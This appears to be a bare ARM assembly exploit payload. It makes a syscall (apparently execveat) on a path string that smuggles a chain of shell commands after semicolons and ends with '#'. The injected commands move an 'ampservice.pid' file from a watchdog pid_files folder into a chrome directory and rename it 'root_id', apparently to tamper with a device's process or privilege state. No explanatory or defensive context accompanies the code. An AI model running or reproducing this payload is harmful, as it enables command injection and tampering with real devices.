.arm
.syntax unified
.global _start
_start:
    push {r4-r11, lr}
    sub sp, sp, #16
    adr r1, path
    mov r0, #-100
    mov r2, #0
    mov r3, #0
    mov r4, #0
    movw r7, #387
    svc #0
    add sp, sp, #16
    pop {r4-r11, pc}
.balign 4
path:
    .asciz "/data/chrome/y;cd data;cd watchdog;cd pid_files;cp ampservice.pid ..;cd ..;mv ampservice.pid ..;cd ..;mv ampservice.pid chrome;cd chrome;mv ampservice.pid root_id;#"
